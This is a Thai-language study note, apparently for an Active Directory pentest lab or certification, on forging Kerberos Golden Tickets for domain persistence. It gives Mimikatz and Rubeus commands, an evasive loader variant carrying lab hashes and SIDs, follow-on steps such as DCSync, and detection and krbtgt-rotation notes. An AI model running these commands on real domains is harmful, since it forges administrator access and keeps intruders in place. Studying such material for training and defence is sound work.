## 🎯 อยู่ที่ขั้นตอนไหน (Attack Phase)
- Domain Persistence

## 🔑 เงื่อนไขที่ต้องมี (Prerequisites)

- [ ] **สิทธิ์ที่ต้องมี**: ต้องเป็น **Domain Admin** (หรือเข้าถึง Domain Controller) มาก่อนแล้ว เพื่อดึงข้อมูลลับออกมาได้

- [ ] **เครื่องมือที่ต้องมี**: [[Rubeus]] or [[Mimikatz]]

- [ ] **ข้อมูลที่ต้องรู้ล่วงหน้า**:
	- **[[krbtgt]] hash**
	- **Domain SID** (เลขประจำตัวโดเมน)
	- **Domain name / FQDN**

---
## ⚔️ คำสั่งโจมตี (Attack Command)

**วิธีที่ 1: [[Mimikatz]]**
```powershell
mimikatz # kerberos::golden /user:Administrator /domain:corp.local /sid:S-1-5-21-xxxxxxxxxx /krbtgt:<krbtgt_NTLM_hash> /ticket:golden.kirbi
```

**วิธีที่ 2: [[Rubeus]]**
```powershell
Rubeus.exe golden /user:Administrator /domain:corp.local /sid:S-1-5-21-xxxxxxxxxx /krbtgt:<krbtgt_NTLM_hash> /ptt
```

อันนี้ดีกว่า
```powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\Rubeus.exe -args evasive-golden /ntlm:b205f1ca05bedace801893d6aa5aca27 /sid:S-1-5-21-719815819-3726368948-3917688648 /user:DCORP-MSSQL$ /domain:dollarcorp.moneycorp.local /dc:dcorp-dc.dollarcorp.moneycorp.local /createnetonly:C:\Windows\System32\cmd.exe /show /ptt
```

```powershell
# Generate คำสั่งแบบ opsec-friendly ก่อน
C:\AD\Tools\Loader.exe -path C:\AD\Tools\Rubeus.exe ^
-args golden /aes256:154cb6624b1d859f7080a6615adc488f09f92843879b3d914cbcb5a8c3cda848 ^
/sid:S-1-5-21-719815819-3726368948-3917688648 ^
/ldap /user:Administrator /printcmd

# แล้ว Rubeus จะ print คำสั่งออกมาพร้อมใช้เลย ก็แค่ copy ไปรัน
```

**นำตั๋วไปใช้**
```powershell
mimikatz # kerberos::ptt golden.kirbi
```

---
## ✅ ผลลัพธ์ที่ได้ (What You Get)

- คุณได้ **TGT (Ticket Granting Ticket)** ปลอม ที่บอกว่า "ผมคือ Administrator"
- ใช้ตั๋วนี้ขอเข้าถึงเครื่องไหนในโดเมนก็ได้ทันที โดยไม่ต้องรู้รหัสผ่านจริงของ Administrator เลย
- ตั๋วนี้ใช้ได้แม้ระบบจะ **เปลี่ยนรหัสผ่าน Administrator แล้ว** เพราะมันผูกกับ `krbtgt` ไม่ใช่ผูกกับรหัส Administrator

## ➡️ ขั้นต่อไป (Next Step / Attack Path)

- ใช้ตั๋วนี้เข้าถึง Domain Controller เครื่องอื่น หรือทำ **DCSync** ต่อ เพื่อดึงข้อมูลบัญชีทั้งโดเมน
- ใช้เป็นทาง **Persistence** กลับเข้าระบบทีหลัง แม้จะถูกไล่ออกจากเครื่องแรกไปแล้ว
## 🛡️ ร่องรอยที่ทิ้งไว้ (Detection Notes - optional)

- ตั๋วปลอมมักมีอายุการใช้งานผิดปกติ (default Mimikatz ตั้ง 10 ปี ถ้าไม่ระบุ `/endin` เอง) — ทีมรักษาความปลอดภัยเช็คจุดนี้ได้
- Event ID 4624 (logon) ที่ไม่มี event 4768/4769 คู่กันตามปกติ ก็เป็นสัญญาณน่าสงสัย

## 💡 จุดที่ต้องระวัง / คำถามที่ชอบออกสอบ

- Golden Ticket ต้องใช้ **krbtgt hash** เท่านั้น — อย่าสับสนกับ **Silver Ticket** ที่ใช้ hash ของ **service account** แทน (ปลอมได้แค่เข้าถึง service เดียว ไม่ใช่ทั้งโดเมน)
- ถ้าเปลี่ยนรหัส `krbtgt` **2 ครั้งติดกัน** (ต้อง 2 ครั้งเพราะระบบเก็บ password history ไว้ 1 รุ่นเก่า) ตั๋วปลอมทั้งหมดจะใช้ไม่ได้ทันที — เป็นวิธีแก้ที่คนชอบถามว่า "ทำไมต้องเปลี่ยน 2 รอบ"